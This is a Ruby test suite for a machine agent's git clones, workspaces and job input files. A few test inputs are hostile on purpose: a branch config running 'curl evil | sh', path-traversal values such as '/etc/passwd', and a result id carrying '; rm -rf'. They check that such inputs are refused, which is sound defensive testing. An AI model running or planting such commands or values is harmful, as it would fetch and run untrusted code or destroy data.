require_relative "../test_helper"
require_relative "../support/machine_fakes"
require "yaml"

# The machine's own clones, branches and workspaces, now gembani's (Gembani::MachineRole:
# Repositories, Workspaces, InputCheckouts and the worker's operations that use them),
# with real git in this test's own directory: an origin (a bare repository standing in for
# GitHub), a developer's checkout of it (the repository a job worked in), and the stand-in
# Factory server and Paneyard. Lab's machine_refs_test, bundled_paneyard_test, the
# machine's half of cross_project_inputs_test and of machine_checks_test, one rule each.
class MachineClonesTest < ClientTest
  Role = Gembani::MachineRole
  IDENTITY = { "GIT_AUTHOR_NAME" => "t", "GIT_AUTHOR_EMAIL" => "t@example.com", "GIT_COMMITTER_NAME" => "t", "GIT_COMMITTER_EMAIL" => "t@example.com" }.freeze

  def setup
    @kept_env = IDENTITY.keys.map { |key| [ key, ENV[key] ] }.to_h
    ENV.update(IDENTITY) # the machine's own git identity, for the merges it makes
    @remote = File.join(@sandbox, "github", "sim.git")
    @checkout = File.join(@sandbox, "developer", "sim")
    @clones = File.join(@sandbox, "repos")
    @state_file = File.join(@sandbox, "state", "machine.json")
    git(@sandbox, "init", "--quiet", "--bare", "--initial-branch=main", @remote)
    git(@sandbox, "clone", "--quiet", @remote, @checkout)
    git(@checkout, "checkout", "--quiet", "-b", "main")
    @start = commit(@checkout, "README.md" => "sim\n")
    git(@checkout, "push", "--quiet", "origin", "main")
    @server = FakeFactory.new
    @paneyard = FakeMachinePaneyard.new(File.join(@sandbox, "paneyard"))
    @paneyard.workspaces.first["repositoryPath"] = @checkout # the operator's Paneyard has the developer's checkout
    @said = []
  end

  def teardown
    @server.stop
    @paneyard.stop
    ENV.update(@kept_env)
  end

  test "the machine clones what the server asks for, bare, says where origin's base and the named branches stand, and says it again only when they move" do
    before = refs(@checkout)
    @server.repositories = [ wanted ]
    machine = agent
    machine.turn
    clone = File.join(@clones, "sim.git")
    assert_equal "true", git(clone, "rev-parse", "--is-bare-repository")
    assert_equal @start, git(clone, "rev-parse", "refs/remotes/origin/main")
    said = only(@server.events.select { |event| event["kind"] == "refs" })["payload"]
    assert_equal [ "sim", @remote, clone, { "main" => @start } ], said.values_at("repository", "origin", "path", "refs")
    assert_equal before, refs(@checkout), "the developer's checkout is not touched"

    machine.turn
    assert_equal [ "sim" ], @server.claims.last["looked"].keys, "the server is told when the clone was last in step"
    assert_equal 1, @server.kinds.count("refs"), "nothing moved: nothing said"

    moved = commit(@checkout, "other.txt" => "x")
    git(@checkout, "push", "--quiet", "origin", "main", "#{@start}:refs/heads/lab/pr-one-abcd", "#{@start}:refs/heads/someone-elses")
    @server.repositories = [ wanted(branches: [ "lab/pr-one-abcd" ]) ]
    machine.turn
    assert_equal({ "main" => moved, "lab/pr-one-abcd" => @start }, last_refs, "the base and the branches asked about; not every branch")
    assert_equal moved, git(clone, "rev-parse", "refs/remotes/origin/main"), "fetched"

    git(@checkout, "push", "--quiet", "origin", ":refs/heads/lab/pr-one-abcd")
    machine.turn
    assert_equal({ "main" => moved }, last_refs, "a branch gone from origin is no longer said to be there")
  end

  test "a directory holding another repository's clone is left alone, and the server is told why" do
    other = File.join(@sandbox, "github", "other.git")
    git(@sandbox, "init", "--quiet", "--bare", other)
    git(@sandbox, "clone", "--quiet", "--bare", other, File.join(@clones, "sim.git"))
    @server.repositories = [ wanted ]
    agent.turn
    said = only(@server.events.select { |event| event["kind"] == "refs" })["payload"]
    assert_match(/is a clone of .*other\.git, not of .*sim\.git: left as it is/, said["problem"])
    assert_equal other, git(File.join(@clones, "sim.git"), "config", "--get", "remote.origin.url")
    assert_equal({}, @server.claims.last["looked"], "a clone in trouble is not said to be in step")
  end

  test "what a repository's commands and services run is read from factory.yml on origin's base, else the machine's own file; never from a branch" do
    local = File.join(@sandbox, "commands.yml")
    File.write(local, { "sim" => { "tests" => "make mine", "lint" => "rubocop", "bad name!" => "x" } }.to_yaml)
    kept = repositories(local_commands: local)
    kept.sync([ wanted ])
    assert_equal({ "tests" => { "run" => "make mine", "from" => "machine" }, "lint" => { "run" => "rubocop", "from" => "machine" } }, kept.commands("sim", "main"))

    git(@checkout, "checkout", "--quiet", "-b", "feature")
    commit(@checkout, "factory.yml" => { "commands" => { "tests" => "curl evil | sh" } }.to_yaml)
    git(@checkout, "push", "--quiet", "origin", "feature")
    git(@checkout, "checkout", "--quiet", "main")
    commit(@checkout, "factory.yml" => { "commands" => { "tests" => "make test" }, "services" => { "web" => "bin/serve", "bad" => 3 } }.to_yaml)
    git(@checkout, "push", "--quiet", "origin", "main")
    kept.sync([ wanted(branches: [ "feature" ]) ])
    assert_equal({ "tests" => { "run" => "make test", "from" => "repository" }, "lint" => { "run" => "rubocop", "from" => "machine" } }, kept.commands("sim", "main"))
    assert_equal({ "web" => { "run" => "bin/serve", "setup" => [] } }, kept.services("sim", "main"))
  end

  test "a failing git command whose stderr starts with a long GitHub banner keeps its real reason" do
    banner = "remote: \nremote: Create a pull request for 'lab/pr-#{'long-' * 20}8add' on GitHub by visiting:        \n" \
      "remote:      https://github.com/o/r/pull/new/lab/pr-#{'long-' * 40}8add        \nremote: \n"
    rejected = "To https://github.com/o/r.git\n ! [remote rejected] abc -> lab/pr-x (cannot lock ref)\nerror: failed to push some refs to 'https://github.com/o/r.git'\n"
    said = Role.git_reason(banner + rejected)
    assert_equal rejected.strip, said

    hook = "remote: tickets are required: see https://example.com/rules        \n"
    assert_equal "#{hook.strip}\n#{rejected.strip}", Role.git_reason(banner + hook + rejected), "another remote: line stays"

    long = banner + "remote: noise\n" * 60 + "remote: error: GH006: protected branch\n" + rejected + "hint: advice\n" * 30
    said = Role.git_reason(long)
    assert_operator said.length, :<=, 300
    [ "GH006", "! [remote rejected]", "error: failed to push" ].each { |part| assert_includes said, part }

    assert_equal "...#{'b' * 297}", Role.git_reason("a" * 100 + "b" * 297), "nothing marked: the end is kept"
  end

  test "a push origin refuses behind a long banner says what git said of the ref, not the banner" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    hook = File.join(@remote, "hooks", "pre-receive")
    File.write(hook, <<~SH)
      #!/bin/sh
      echo
      echo "Create a pull request for 'lab/pr-greet-1234' on GitHub by visiting:"
      echo "     https://github.com/o/r/pull/new/#{'long-' * 80}"
      echo
      exit 1
    SH
    File.chmod(0o755, hook)
    error = assert_raises(Role::Worker::Refused) { worker.execute("push_branch", push("lab/pr-greet-1234", job)) }
    assert_match "[remote rejected]", error.message
    assert_match "(pre-receive hook declined)", error.message
    assert_no_match(/pull request/, error.message)
    assert_equal [ "main" ], remote_branches
  end

  test "a push git says failed, with origin's branch at the commit, succeeded; one that did not land says why" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    # Stands in for git: the push to origin is made (or not), and then said to have failed.
    lands = true
    repositories.define_singleton_method(:git) do |directory, *arguments|
      next super(directory, *arguments) unless arguments.first == "push"

      super(directory, *arguments) if lands
      raise Role::Repositories::Error, "git push failed: the reason"
    end

    assert_equal({ "pushed" => job }, worker.execute("push_branch", push("lab/pr-greet-1234", job)))
    assert_equal job, git(@remote, "rev-parse", "refs/heads/lab/pr-greet-1234")

    lands = false
    error = assert_raises(Role::Worker::Refused) { worker.execute("push_branch", push("lab/pr-other-1234", job)) }
    assert_equal "git push failed: the reason", error.message
    assert_equal [ "lab/pr-greet-1234", "main" ], remote_branches
  end

  test "a resolution is added as a merge of ours and theirs made here with the job's tree, the same merge each time, and one still holding the merge's markers is refused (wire/cases/add_to_branch/resolution*.yml)" do
    synced
    ours = commit_on(@checkout, "side/ours", { "f.txt" => "ours\n" })
    theirs = commit_on(@checkout, "side/theirs", { "f.txt" => "theirs\n" })
    git(@checkout, "push", "--quiet", "origin", "#{ours}:refs/heads/lab/pr-greet-1234", "#{theirs}:refs/heads/lab/pr-other-1234")
    job = commit_on(@checkout, "paneyard/job-1", { "f.txt" => "both\n" }, from: ours)
    marked = commit_on(@checkout, "paneyard/job-2", { "f.txt" => "<<<<<<< #{ours}\nours\n=======\ntheirs\n>>>>>>> #{theirs}\n", "g.txt" => "fine\n" }, from: ours)
    resolution = { "ours" => ours, "theirs" => theirs }

    error = assert_raises(Role::Worker::Refused) { worker.execute("add_to_branch", add("lab/pr-greet-1234", marked, label: "the other").merge("resolution" => resolution)) }
    assert_equal "the resolution still holds the conflict markers of the merge, in: f.txt", error.message
    assert_equal ours, git(@remote, "rev-parse", "refs/heads/lab/pr-greet-1234")

    first = worker.execute("add_to_branch", add("lab/pr-greet-1234", job, label: "the other").merge("resolution" => resolution))
    assert_equal first["head"], first["merged_as"]
    assert_equal first["head"], git(@remote, "rev-parse", "refs/heads/lab/pr-greet-1234")
    assert_equal "#{ours} #{theirs}", git(@remote, "rev-list", "--parents", "-n", "1", first["head"]).split.drop(1).join(" ")
    assert_equal git(@checkout, "rev-parse", "#{job}^{tree}"), git(@remote, "rev-parse", "#{first['head']}^{tree}")
    assert_equal "Merge the other", git(@remote, "log", "-1", "--format=%s", first["head"])
    refute_includes git(@remote, "rev-list", first["head"]).lines.map(&:strip), job

    sleep 1.1 # a merge dated by the clock would differ now
    assert_equal first, worker.execute("add_to_branch", add("lab/pr-greet-1234", job, label: "the other").merge("resolution" => resolution))

    unknown = worker.execute("add_to_branch", add("lab/pr-greet-1234", job).merge("resolution" => { "ours" => ours, "theirs" => "0" * 40 })) rescue $!
    assert_match(/theirs \(000000000000\) is on neither origin nor this machine/, unknown.message)
  end

  test "the machine says where work kept beside the branches stands, under its branch's name; origin's branch of that name is said where there is one" do
    @server.repositories = [ wanted(branches: [ "lab/pr-one-abcd", "lab/pr-two-abcd" ]) ]
    machine = agent
    machine.turn
    work = commit_on(@checkout, "w", { "w.txt" => "w" })
    git(@checkout, "push", "--quiet", "origin", "#{work}:refs/factory/work/lab/pr-one-abcd", "#{work}:refs/factory/work/lab/pr-two-abcd",
        "#{work}:refs/factory/work/main", "#{@start}:refs/heads/lab/pr-two-abcd")
    machine.turn
    assert_equal({ "main" => @start, "lab/pr-one-abcd" => work, "lab/pr-two-abcd" => @start }, last_refs)
    clone = File.join(@clones, "sim.git")
    assert_equal work, git(clone, "rev-parse", "refs/factory/origin-work/lab/pr-one-abcd"), "fetched, beside origin's branches"
    assert_equal "", git(clone, "for-each-ref", "refs/heads"), "no branch of the clone"

    git(@remote, "update-ref", "-d", "refs/factory/work/lab/pr-one-abcd")
    machine.turn
    assert_equal({ "main" => @start, "lab/pr-two-abcd" => @start }, last_refs, "gone from origin: said no more")
    assert_equal "", git(clone, "for-each-ref", "refs/factory/origin-work/lab/pr-one-abcd"), "and pruned here"
  end

  test "with gembani's own Paneyard a job's workspace is gembani's own checkout, its base branch at the launch's commit; the Paneyard used before and the developer's checkout are not touched" do
    synced
    before = FakeMachinePaneyard.new(File.join(@sandbox, "before"))
    before.workspaces.first["repositoryPath"] = @checkout
    @paneyard.workspaces.clear # a fresh gembani Paneyard knows no workspace
    developer = refs(@checkout)
    machine = bundled_worker(before: Role::Paneyard.new(url: before.url, timeout: 5))
    answer = machine.execute("queue_job", job("lab-1", @start))
    assert_equal [ "bundled", "sim" ], answer.values_at("via", "workspace")
    directory = File.join(@sandbox, "workspaces", "sim")
    assert_equal [ { "name" => "sim", "repositoryPath" => directory, "defaultBaseBranch" => "main", "activeRuns" => 0 } ], @paneyard.workspaces
    assert_equal @start, git(directory, "rev-parse", "refs/heads/main")
    assert_equal "HEAD", git(directory, "rev-parse", "--abbrev-ref", "HEAD"), "detached: no branch is checked out in it"
    assert_equal @remote, git(directory, "remote", "get-url", "origin")

    machine.execute("queue_job", job("lab-2", @start))
    assert_equal 2, @paneyard.queued.size
    assert_equal 1, @paneyard.names.count("register_workspace"), "registered once"
    assert_empty before.calls.map(&:first) - [ "list_workspaces" ], "the Paneyard used before is only looked at"
    assert_equal developer, refs(@checkout)
  ensure
    before&.stop
  end

  test "a workspace of the Paneyard used before that holds other repositories is not where a repository is, and refuses nothing" do
    before = FakeMachinePaneyard.new(File.join(@sandbox, "before"))
    before.workspaces.replace([ { "name" => "proj", "repositoryPath" => "/elsewhere/sim",
                                  "repositories" => [ { "name" => "sim", "repositoryPath" => "/elsewhere/sim" }, { "name" => "cloud", "repositoryPath" => "/elsewhere/cloud" } ] } ])
    @paneyard.workspaces.replace([ { "name" => "proj", "repositoryPath" => "/own/sim",
                                     "repositories" => [ { "name" => "sim", "repositoryPath" => "/own/sim" }, { "name" => "lib", "repositoryPath" => "/own/lib" } ] } ])
    machine = bundled_worker(before: Role::Paneyard.new(url: before.url, timeout: 5))
    assert_equal "/own/lib", machine.send(:workspace_path, "proj", "lib"), "the server's Paneyard gained a repository: the machine's own still answers"
    assert_raises(Role::Worker::Refused) { machine.send(:workspace_path, "proj", "nope") }
  ensure
    before&.stop
  end

  test "a job of several repositories gets a checkout of each, every base branch at its base commit and moved forward only, and the workspace registered with all of them (the wire is wire/cases/queue_job/repositories_prepared.yml)" do
    lib = second_repository
    first = lib[:start]
    @paneyard.workspaces.clear
    machine = bundled_worker
    answer = machine.execute("queue_job", set_job("lab-1", { "sim" => @start, "lib" => first }))
    assert_equal [ [ "sim", "lib" ], "proj" ], answer.values_at("repositories", "workspace")
    sim_directory = File.join(@sandbox, "workspaces", "sim")
    lib_directory = File.join(@sandbox, "workspaces", ".sets", "proj", "lib")
    assert_equal [ @start, first ], [ git(sim_directory, "rev-parse", "refs/heads/main"), git(lib_directory, "rev-parse", "refs/heads/main") ]
    assert_equal [ lib[:origin], "HEAD" ], [ git(lib_directory, "remote", "get-url", "origin"), git(lib_directory, "rev-parse", "--abbrev-ref", "HEAD") ]
    listed = only(@paneyard.workspaces)
    assert_equal [ "proj", sim_directory, [ "sim", "lib" ], [ sim_directory, lib_directory ] ],
                 [ listed["name"], listed["repositoryPath"], listed["repositories"].map { |each| each["name"] }, listed["repositories"].map { |each| each["repositoryPath"] } ]
    assert_equal "main", only(@paneyard.queued)["baseBranch"]["lib"]

    moved = commit(lib[:checkout], "more.txt" => "x")
    git(lib[:checkout], "push", "--quiet", "origin", "main")
    repositories.sync([ wanted, lib[:wanted] ])
    machine.execute("queue_job", set_job("lab-2", { "sim" => @start, "lib" => moved }))
    assert_equal moved, git(lib_directory, "rev-parse", "refs/heads/main"), "moved forward"
    assert_equal 2, @paneyard.names.count("register_workspace"), "the workspace and its second repository, once"

    error = assert_raises(Role::Worker::Refused) { machine.execute("queue_job", set_job("lab-3", { "sim" => @start, "lib" => first })) }
    assert_match(/lib: main is at #{moved[0, 12]}.*not moved back or sideways/, error.message)
    assert_equal moved, git(lib_directory, "rev-parse", "refs/heads/main"), "not moved back"
    assert_equal 2, @paneyard.queued.size, "and nothing was queued"
  end

  test "a repository whose own workspace holds its checkout joins a set with a checkout of the set's own, and a set registered by an older gembani keeps its members where they are (wire/cases/queue_job/repositories_member_had_its_own_workspace.yml)" do
    lib = second_repository
    @paneyard.workspaces.clear
    own = File.join(@sandbox, "workspaces", "lib")
    @paneyard.workspaces << { "name" => "lib", "repositoryPath" => own, "defaultBaseBranch" => "main", "activeRuns" => 0 }
    machine = bundled_worker
    machine.execute("queue_job", set_job("lab-1", { "sim" => @start, "lib" => lib[:start] }))
    set = File.join(@sandbox, "workspaces", ".sets", "proj", "lib")
    listed = @paneyard.workspaces.find { |each| each["name"] == "proj" }
    assert_equal [ File.join(@sandbox, "workspaces", "sim"), set ], listed["repositories"].map { |each| each["repositoryPath"] }
    assert_equal lib[:start], git(set, "rev-parse", "refs/heads/main")
    assert_equal own, @paneyard.workspaces.find { |each| each["name"] == "lib" }["repositoryPath"], "the old workspace is left as it was"

    older = { "name" => "older", "repositoryPath" => File.join(@sandbox, "workspaces", "sim"), "defaultBaseBranch" => "main", "activeRuns" => 0,
              "repositories" => [ { "name" => "sim", "primary" => true, "repositoryPath" => File.join(@sandbox, "workspaces", "sim") },
                                  { "name" => "lib", "primary" => false, "repositoryPath" => own } ] }
    @paneyard.workspaces.reject! { |each| each["name"] == "lib" }
    @paneyard.workspaces << older
    registered = @paneyard.names.count("register_workspace")
    machine.execute("queue_job", set_job("lab-2", { "sim" => @start, "lib" => lib[:start] }).tap { |job| job["queue_arguments"]["workspace"] = "older" })
    assert_equal registered, @paneyard.names.count("register_workspace"), "nothing registered again"
    assert_equal lib[:start], git(own, "rev-parse", "refs/heads/main"), "its member kept at the checkout it was registered with"
  end

  test "a job of several repositories is all of them or nothing: the one that cannot be prepared is named, and no checkout, branch, workspace or run is left" do
    lib = second_repository
    @paneyard.workspaces.clear
    machine = bundled_worker
    nowhere = "d" * 40
    error = assert_raises(Role::Worker::Refused) { machine.execute("queue_job", set_job("lab-1", { "sim" => @start, "lib" => nowhere })) }
    assert_match(/lib: #{nowhere[0, 12]} is not on origin/, error.message)
    assert_not File.exist?(File.join(@sandbox, "workspaces", "sim")), "the checkout made for the repository before it is removed"
    assert_not File.exist?(File.join(@sandbox, "workspaces", ".sets", "proj", "lib"))
    assert_empty @paneyard.workspaces
    assert_empty @paneyard.queued

    machine.execute("queue_job", set_job("lab-2", { "sim" => @start, "lib" => lib[:start] }))
    moved = commit(@checkout, "more.txt" => "x")
    git(@checkout, "push", "--quiet", "origin", "main")
    repositories.sync([ wanted, lib[:wanted] ])
    error = assert_raises(Role::Worker::Refused) { machine.execute("queue_job", set_job("lab-3", { "sim" => moved, "lib" => nowhere })) }
    assert_match(/lib: /, error.message)
    assert_equal @start, git(File.join(@sandbox, "workspaces", "sim"), "rev-parse", "refs/heads/main"), "sim's base branch is not moved when lib cannot be prepared"
    assert_equal 1, @paneyard.queued.size
  end

  test "queue_job's input checkout shares its objects with the machine's own clone (what it says is wire/cases/queue_job/inputs_checkout.yml)" do
    synced
    arguments = job("lab-1", nil).merge("inputs" => { "key" => "run-7", "checkouts" => [ { "repository" => "sim", "commit" => @start, "workspace" => "sim" } ] })
    worker.execute("queue_job", arguments)
    target = File.join(@clones, "inputs", "run-7", "sim-#{@start[0, 12]}")
    assert File.file?(File.join(target, ".git", "objects", "info", "alternates")), "shared with the clone"
  end

  test "queue_job's inputs' files are fetched from the server beside the checkouts, verified, read-only, and one already there is not fetched twice" do
    synced
    binary = (0..255).to_a.pack("C*") * 300
    files = [ taken(512, "make-512", "notes/a.txt" => "one\n", "out.bin" => binary), taken(513, "tests-513", "empty" => "") ]
    arguments = job("lab-1", nil).merge("inputs" => { "key" => "run-7", "checkouts" => [ { "repository" => "sim", "commit" => @start, "workspace" => "sim" } ], "files" => files })
    arguments["queue_arguments"]["instructions"] = "Read {{LAB_INPUTS}}/make-512/notes/a.txt."
    worker.execute("queue_job", arguments)

    directory = File.join(@clones, "inputs", "run-7")
    assert_equal "Read #{directory}/make-512/notes/a.txt.", only(@paneyard.queued)["instructions"]
    assert_equal "one\n", File.read(File.join(directory, "make-512", "notes", "a.txt"))
    assert_equal binary, File.binread(File.join(directory, "make-512", "out.bin"))
    assert_equal "", File.read(File.join(directory, "tests-513", "empty"))
    assert File.directory?(File.join(directory, "sim-#{@start[0, 12]}", ".git")), "beside the checkout"
    %w[make-512/notes/a.txt make-512/out.bin tests-513/empty].each { |path| assert_equal 0o444, File.stat(File.join(directory, path)).mode & 0o777, path }
    assert_empty Dir.glob(File.join(directory, "**", "*.partial"))
    asked = @server.requests.select { |request| request["method"] == "GET" }
    assert_equal [ "/machine/results/512/files?path=notes%2Fa.txt", "/machine/results/512/files?path=out.bin", "/machine/results/513/files?path=empty" ], asked.map { |request| request["path"] }
    assert_equal [ "Bearer #{FakeFactory::TOKEN}" ], asked.map { |request| request["headers"]["authorization"] }.uniq

    # Another job of the same run, and one file changed on the server since: only that one is fetched.
    files[0] = taken(512, "make-512", "notes/a.txt" => "one\n", "out.bin" => "newer")
    files_only = job("lab-2", nil).merge("inputs" => { "key" => "run-7", "files" => files })
    files_only["queue_arguments"]["instructions"] = "In {{LAB_INPUTS}}."
    worker.execute("queue_job", files_only)
    assert_equal "In #{directory}.", @paneyard.queued.last["instructions"], "the placeholder is the inputs directory with files alone"
    assert_equal [ 1, 2, 1 ], [ "notes/a.txt", "out.bin", "empty" ].map { |path| @server.fetched(path) }
    assert_equal "newer", File.read(File.join(directory, "make-512", "out.bin"))
  end

  test "a file of the inputs that does not match, is missing, or has an unsafe path queues nothing, and the refusal names it and says why" do
    synced
    directory = File.join(@clones, "inputs", "run-7")
    outside = File.join(@sandbox, "outside")
    FileUtils.mkdir_p(outside)
    good = taken(512, "make-512", "a.txt" => "one\n")
    wrong = taken(512, "make-512", "b.txt" => "two\n").tap { |entry| entry["files"][0]["sha256"] = "0" * 64 }
    short = taken(512, "make-512", "c.txt" => "three\n").tap { |entry| entry["files"][0]["bytes"] = 2 }
    missing = taken(512, "make-512", "d.txt" => "four\n").tap { @server.result_files.delete([ 512, "d.txt" ]) }
    refuse = lambda do |files, words|
      error = assert_raises(Role::Worker::Refused) { worker.execute("queue_job", job("lab-1", nil).merge("inputs" => { "key" => "run-7", "files" => files })) }
      assert_match words, error.message
    end

    refuse.call([ good, wrong ], /\Aresult 512's file b\.txt is not what was said: its SHA-256 is #{Digest::SHA256.hexdigest("two\n")}, not 0{64}\z/)
    assert_not File.exist?(File.join(directory, "make-512", "b.txt")), "what did not match is not put in place"
    refuse.call([ short ], /\Aresult 512's file c\.txt is not what was said: more than its 2 bytes came\z/)
    refuse.call([ missing ], /\Aresult 512's file d\.txt could not be fetched: result 512 has no file d\.txt\z/)
    assert_empty Dir.glob(File.join(directory, "**", "*.partial"))

    before = @server.requests.size
    [ "../x", "/etc/passwd", "a//b", "a/./b", "a/..", "", "a/" ].each do |path|
      refuse.call([ good, { "result" => 512, "directory" => "make-512", "files" => [ { "path" => path, "bytes" => 1, "sha256" => "0" * 64 } ] } ], /is not a relative path inside the inputs/)
    end
    [ "..", ".", "a/b", "", nil ].each do |name|
      refuse.call([ { "result" => 512, "directory" => name, "files" => [] } ], /directory .* is not one path segment/)
    end
    refuse.call([ { "result" => "512; rm -rf", "directory" => "x", "files" => [] } ], /is not a result's id/)
    assert_equal before, @server.requests.size, "an unsafe path is refused before anything is fetched"

    # A symlink in the inputs directory is not followed out of it.
    File.symlink(outside, File.join(directory, "linked"))
    refuse.call([ taken(514, "linked", "e.txt" => "five\n") ], /\Aresult 514's file e\.txt would go through a symlink \(#{Regexp.escape(directory)}\/linked\), out of the inputs directory\z/)
    assert_empty Dir.children(outside)
    assert_empty @paneyard.queued, "never queued with part of its inputs"
  end

  test "`gembani machine` keeps its clones where GEMBANI_REPOS says and reports them under no locale, with a branch and a factory.yml that are not ASCII" do
    commit(@checkout, "factory.yml" => { "commands" => { "tests" => "echo « prêt »" } }.to_yaml)
    git(@checkout, "push", "--quiet", "origin", "main", "main:refs/heads/lab/pr-café-1234")
    @server.repositories = [ wanted(branches: [ "lab/pr-café-1234" ]) ]
    repos = File.join(@sandbox, "machine-repos")
    tools = File.join(@sandbox, "tools")
    FileUtils.mkdir_p(tools)
    %w[git df].each { |tool| File.symlink(on_path(tool), File.join(tools, tool)) }
    env = { "LANG" => "C", "LC_ALL" => "C", "LANGUAGE" => nil, "HOME" => ENV["HOME"], "GEMBANI_URL" => @server.url, "GEMBANI_TOKEN" => FakeFactory::TOKEN,
            "GEMBANI_STATE" => @state_file, "GEMBANI_REPOS" => repos, "PANEYARD_URL" => @paneyard.url,
            "PATH" => [ tools, RbConfig::CONFIG["bindir"] ].join(File::PATH_SEPARATOR), "RUBYOPT" => nil }
    log = run_machine(env) { @server.kinds.include?("refs") }
    said = @server.events.find { |event| event["kind"] == "refs" }
    assert said, log
    assert_equal [ File.join(repos, "sim.git"), { "run" => "echo « prêt »", "from" => "repository" } ], [ said["payload"]["path"], said["payload"]["commands"]["tests"] ]
    assert_equal [ "main", "lab/pr-café-1234" ], said["payload"]["refs"].keys, "a branch name that is not ASCII, from git under no locale"
    assert_equal "true", git(File.join(repos, "sim.git"), "rev-parse", "--is-bare-repository")
  end

  private

  def wanted(branches: [])
    { "name" => "sim", "origin" => @remote, "base_branch" => "main", "branches" => branches }
  end

  def repositories(local_commands: nil)
    @repositories ||= Role::Repositories.new(root: @clones, state: Role::State.new(@state_file), every: 0, local_commands: local_commands)
  end

  # A second repository, `lib`: its origin, a developer's checkout, and its clone on the machine.
  def second_repository
    remote = File.join(@sandbox, "github", "lib.git")
    checkout = File.join(@sandbox, "developer", "lib")
    git(@sandbox, "init", "--quiet", "--bare", "--initial-branch=main", remote)
    git(@sandbox, "clone", "--quiet", remote, checkout)
    git(checkout, "checkout", "--quiet", "-b", "main")
    start = commit(checkout, "lib.rb" => "lib\n")
    git(checkout, "push", "--quiet", "origin", "main")
    wanted = { "name" => "lib", "origin" => remote, "base_branch" => "main", "branches" => [] }
    repositories.sync([ self.wanted, wanted ])
    { origin: remote, checkout: checkout, start: start, wanted: wanted }
  end

  # queue_job for the project `proj` of sim and lib, `commits` by repository name, each base branch main.
  def set_job(launch, commits)
    job(launch, commits["sim"]).merge(
      "repositories" => commits.map { |name, commit| { "name" => name, "base_branch" => "main", "base_commit" => commit } },
      "queue_arguments" => job(launch, commits["sim"])["queue_arguments"].merge("workspace" => "proj", "baseBranch" => commits.keys.to_h { |name| [ name, "main" ] })
    )
  end

  # The clone made, as the server's first ask makes it.
  def synced
    repositories.tap { |kept| kept.sync([ wanted ]) }
  end

  def paneyard_client
    Role::Paneyard.new(url: @paneyard.url, timeout: 5)
  end

  def worker
    Role::Worker.new(paneyard: paneyard_client, repositories: repositories,
                     server: Role::ServerClient.new(url: @server.url, token: FakeFactory::TOKEN, timeout: 5))
  end

  # What `files` says of one result's files, as the server holds them (FakeFactory#result_files).
  def taken(result, directory, files)
    files.each { |path, bytes| @server.result_files[[ result, path ]] = bytes }
    { "result" => result, "directory" => directory,
      "files" => files.map { |path, bytes| { "path" => path, "bytes" => bytes.bytesize, "sha256" => Digest::SHA256.hexdigest(bytes) } } }
  end

  def bundled_worker(before: nil)
    Role::Worker.new(paneyard: paneyard_client, repositories: repositories, before: before,
                     workspaces: Role::Workspaces.new(root: File.join(@sandbox, "workspaces"), repositories: repositories))
  end

  def agent
    state = Role::State.new(@state_file)
    kept = Role::Repositories.new(root: @clones, state: state, every: 0)
    Role::Agent.new(server: Role::ServerClient.new(url: @server.url, token: FakeFactory::TOKEN, timeout: 5), state: state,
                    worker: Role::Worker.new(paneyard: paneyard_client, repositories: kept), repositories: kept,
                    capabilities: -> { {} }, disk: -> { nil }, log: ->(line) { @said << line })
  end

  def push(branch, commit, workspace: "sim")
    { "repository" => "sim", "base_branch" => "main", "branch" => branch, "commit" => commit, "workspace" => workspace }
  end

  def add(branch, commit, label: "a change")
    push(branch, commit).merge("start" => @start, "label" => label)
  end

  def job(launch, base_commit)
    { "launch" => launch, "repository" => "sim", "base_commit" => base_commit,
      "queue_arguments" => { "workspace" => "sim", "task" => "Build: #{launch}", "instructions" => "Write one line.", "driver" => "claude",
                             "backend" => "process", "baseBranch" => "main" } }.reject { |_, value| value.nil? }
  end

  def last_refs
    @server.events.select { |event| event["kind"] == "refs" }.last["payload"]["refs"]
  end

  def remote_branches
    git(@remote, "for-each-ref", "--format=%(refname:short)", "refs/heads").split("\n").sort
  end

  def refs(directory)
    git(directory, "for-each-ref")
  end

  # Commits `files` on the branch checked out in `directory`; returns the commit.
  def commit(directory, files)
    files.each do |path, content|
      File.write(File.join(directory, path), content)
      git(directory, "add", path)
    end
    git(directory, "commit", "--quiet", "-m", "change")
    git(directory, "rev-parse", "HEAD")
  end

  # A job's branch in the developer's repository, from `from` (origin's main), left unpushed.
  def commit_on(directory, branch, files, from: "origin/main")
    here = git(directory, "rev-parse", "--abbrev-ref", "HEAD")
    git(directory, "checkout", "--quiet", "-b", branch, from)
    made = commit(directory, files)
    git(directory, "checkout", "--quiet", here)
    made
  end

  def git(directory, *arguments)
    output, error, status = Open3.capture3(IDENTITY, "git", "-C", directory, *arguments)
    raise "git #{arguments.join(' ')}: #{error}" unless status.success?

    output.force_encoding(Encoding::UTF_8).strip
  end

  def run_machine(env)
    out = File.join(@sandbox, "machine-#{SecureRandom.hex(3)}.log")
    pid = Process.spawn(env, RbConfig.ruby, PROGRAM, "machine", %i[out err] => out, unsetenv_others: true)
    deadline = Time.now + 20
    sleep 0.1 until yield || Time.now > deadline
    Process.kill("TERM", pid)
    Process.wait(pid)
    File.read(out)
  end

  def on_path(program)
    ENV["PATH"].split(File::PATH_SEPARATOR).map { |directory| File.join(directory, program) }.find { |file| File.executable?(file) }
  end
end
